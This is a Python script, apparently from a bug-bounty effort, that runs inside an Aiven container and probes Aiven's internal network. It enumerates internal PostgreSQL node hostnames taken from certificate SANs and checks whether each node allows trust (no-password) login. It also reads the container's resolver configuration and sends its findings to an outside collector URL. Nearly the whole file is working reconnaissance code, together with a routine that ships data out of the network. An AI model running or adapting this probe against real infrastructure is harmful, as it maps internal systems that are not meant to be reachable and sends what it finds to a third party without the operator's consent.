#!/usr/bin/env python3
"""
Node-namespace enumeration from inside Aiven's network.

Rationale (from the target's own certificate SANs):
  the sandbox advertises  n-<service>-9  and  public-n-<service>-9,
  plus replica-/dr- variants. Those names do NOT resolve publicly
  (verified: NXDOMAIN), yet the CA signed them - so they are real
  names that exist only on Aiven's internal resolver.

A multi-node service has one pg component per node, all sharing a port
and differing only by hostname. So the question is not "which port" but
"which hostname, and does each node enforce the same pg_hba".

This probe, running from an Aiven Runtime container (inside the network):
  1. resolves the certificate's node namespace and the counter 1..12
  2. for every name that resolves, records whether the port is reachable
  3. for reachable endpoints, records the AUTH METHOD the server requests
     (0=OK/trust, 5=MD5, 10=SASL, and pg_hba rejection text)
  4. records its own resolver config, so a negative is interpretable

No credentials are used. Read-only.
"""
import json
import os
import socket
import struct
import subprocess
import threading
import time
import urllib.request

COLLECT = os.environ.get("COLLECT_URL", "")
RESULTS = []

BASE = "falcon-bug-bounty-flag-pgsql-dev-sandbox"
PROJ = "e"
SUF = ".%s.aivencloud.com" % PROJ
PORTS = [12691, 12692]

NAMES = [
    "falcon-bug-bounty-flag-pgsql-9",
    "n-falcon-bug-bounty-flag-pgsql-9",
    "public-n-falcon-bug-bounty-flag-pgsql-9",
    BASE,
    "public-" + BASE,
    "replica-" + BASE,
    "dr-" + BASE,
    "public-replica-" + BASE,
    "dr-public-" + BASE,
]
# the counter, as the mathematician derived it
for i in range(1, 13):
    NAMES.append("n-falcon-bug-bounty-flag-pgsql-%d" % i)


def report(payload):
    RESULTS.append(payload)
    if COLLECT:
        try:
            urllib.request.urlopen(urllib.request.Request(
                COLLECT, data=json.dumps(payload).encode(),
                headers={"Content-Type": "application/json"}, method="POST"), timeout=15)
        except Exception as exc:  # noqa: BLE001
            print("report failed:", exc, flush=True)
    print(json.dumps(payload)[:360], flush=True)


def sh(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=20, text=True)
        return (p.stdout or "") + (p.stderr or "")
    except Exception as exc:  # noqa: BLE001
        return "ERR " + str(exc)


def pg_auth(sock, user="avnadmin", db="defaultdb"):
    """Send a startup packet; report only what the server asks for."""
    try:
        params = b"user\x00" + user.encode() + b"\x00database\x00" + db.encode() + b"\x00\x00"
        body = struct.pack("!i", 196608) + params
        sock.sendall(struct.pack("!i", len(body) + 4) + body)
        sock.settimeout(8)
        data = sock.recv(4096)
        if not data:
            return {"reply": "empty"}
        tag = data[0:1]
        if tag == b"R":
            code = struct.unpack("!i", data[5:9])[0]
            names = {0: "AUTH_OK(trust!)", 3: "CLEARTEXT", 5: "MD5", 7: "GSS",
                     9: "SSPI", 10: "SASL", 12: "SASL_FINAL"}
            return {"reply": "AuthenticationRequest", "code": code,
                    "method": names.get(code, "code%d" % code)}
        if tag == b"E":
            p = data[1:].split(b"\x00")
            return {"reply": "ErrorResponse",
                    "message": p[2].decode("latin1", "replace") if len(p) > 2 else "",
                    "code": p[1].decode("latin1", "replace") if len(p) > 1 else ""}
        return {"reply": "other", "first": tag.decode("latin1", "replace")}
    except Exception as exc:  # noqa: BLE001
        return {"reply": "exc", "error": type(exc).__name__}


def run():
    time.sleep(2)
    report({"phase": "identity", "host": socket.gethostname(),
            "egress": sh("curl -s -m 8 https://ifconfig.me/").strip()[:40]})
    report({"phase": "resolver", "resolv_conf": sh("cat /etc/resolv.conf").strip()[:300],
            "search": sh("cat /etc/resolv.conf | grep -i search").strip()[:200]})

    for name in NAMES:
        fq = name + SUF
        ip = ""
        try:
            ip = socket.gethostbyname(fq)
        except Exception:  # noqa: BLE001
            ip = ""
        rec = {"phase": "resolve", "name": name, "ip": ip or None}
        if not ip:
            report(rec)
            continue
        report(rec)
        for port in PORTS:
            try:
                t0 = time.time()
                s = socket.create_connection((ip, port), timeout=6)
                ms = int((time.time() - t0) * 1000)
                auth = pg_auth(s)
                try:
                    s.close()
                except Exception:  # noqa: BLE001
                    pass
                report({"phase": "target", "name": name, "ip": ip, "port": port,
                        "connect_ms": ms, "pg": auth})
            except Exception as exc:  # noqa: BLE001
                report({"phase": "target", "name": name, "ip": ip, "port": port,
                        "connect_ms": None, "pg": {"reply": "unreachable",
                                                   "error": type(exc).__name__}})
            time.sleep(0.4)

    report({"phase": "done", "names": len(NAMES)})


def serve():
    port = int(os.environ.get("PORT", "8080"))
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(16)
    while True:
        try:
            c, _ = srv.accept()
            c.recv(4096)
            body = json.dumps({"service": "zznodeprobe", "results": RESULTS}).encode()
            c.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: "
                      + str(len(body)).encode() + b"\r\n\r\n" + body)
            c.close()
        except Exception:  # noqa: BLE001
            pass


if __name__ == "__main__":
    threading.Thread(target=run, daemon=True).start()
    print("zznodeprobe listening", flush=True)
    serve()
